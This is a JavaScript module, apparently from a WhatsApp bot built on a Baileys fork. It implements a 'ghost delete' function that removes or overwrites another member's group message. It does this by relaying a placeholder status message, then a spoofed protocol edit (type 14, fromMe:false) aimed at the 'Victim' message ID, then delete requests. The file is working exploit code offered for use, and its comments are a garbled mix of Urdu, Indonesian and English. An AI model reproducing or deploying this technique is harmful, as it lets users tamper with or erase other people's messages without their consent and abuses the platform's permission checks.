// cr: Abdul MD
// lib/ghostdel.js — "ghost delete" paigham shakhs doosra Group mein (istemal hota hai plugins/owner/dmsg.js & plugins/owner/dmsg-trigger.hook.js)
// Following EXACT order & score fromMe se plugin dmsg default Abdul MD jo ho chuka Proven Road mein fork baileys ye
// (lib/kernel/plugins/owner/dmsg.js purana / _backup_lama/dmsg.js.bak): placeholder groupStatusMessageV2 phir
// protocolMessage(type 14, key.fromMe:false) jo menargetkan ID paigham Victim, phir doosra paigham help karein delete kiya gaya
// ke sath fromMe:false (placeholder) / fromMe:true (nateeja edit) — score fromMe ye Nahi ijazat exchanged.
'use strict'

const bursts = new Map() // groupJid -> [timestamp, ...]
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))

const idOf = (v) => (typeof v === 'string' && v ? v : (v && typeof v === 'object' && (v.key?.id || v.id)) || null)

// Option sakta hai ditaruh mein config.js: dmsg: { ghostDelay, ghostBurst, ghostBurstWindow }
function opts(config = {}) {
  const c = config?.dmsg ?? {}
  const num = (k, d, min = 0) => (Number.isFinite(Number(c[k])) && Number(c[k]) >= min && c[k] !== '' && c[k] != null ? Number(c[k]) : d)
  return { ghostDelay: num('ghostDelay', 100), ghostBurst: num('ghostBurst', 10), ghostBurstWindow: num('ghostBurstWindow', 10000) }
}

function recent(group, windowMs) {
  const now = Date.now()
  const list = (bursts.get(group) || []).filter((t) => now - t < windowMs)
  bursts.set(group, list)
  return list
}
const limited = (group, o) => !!o.ghostBurst && recent(group, o.ghostBurstWindow).length >= o.ghostBurst
const mark = (group, o) => bursts.set(group, [...recent(group, o.ghostBurstWindow), Date.now()])

async function ghostDelete(sock, chat, target, config) {
  const targetId = idOf(target)
  if (!sock || typeof sock.relayMessage !== 'function') throw new Error('sock.relayMessage nahi Available')
  if (!chat || !targetId) throw new Error('Chat ya ID paigham target nahi Complete')
  const { ghostDelay } = opts(config)

  const placeholder = idOf(
    await sock.relayMessage(chat, { groupStatusMessageV2: { message: { extendedTextMessage: { text: '', contextInfo: { isGroupStatus: true } } } } }, {})
  )
  if (!placeholder) throw new Error('ID paigham placeholder ghost khali')

  const edit = idOf(
    await sock.relayMessage(
      chat,
      {
        protocolMessage: {
          key: { jid: chat, fromMe: false, id: placeholder }, // fromMe:false yahan SENGAJA, ke mutabiq plugin asli jo Proven Road
          type: 14,
          editedMessage: { extendedTextMessage: { text: '\0', contextInfo: { isGroupStatus: false } } }
        }
      },
      { messageId: targetId }
    )
  )

  if (ghostDelay > 0) await sleep(ghostDelay)

  await Promise.allSettled([
    sock.sendMessage(chat, { delete: { remoteJid: chat, id: placeholder, fromMe: false } }),
    sock.sendMessage(chat, { delete: { remoteJid: chat, id: edit, fromMe: true } })
  ])
  return true
}

module.exports = { ghostDelete, idOf, opts, limited, mark }
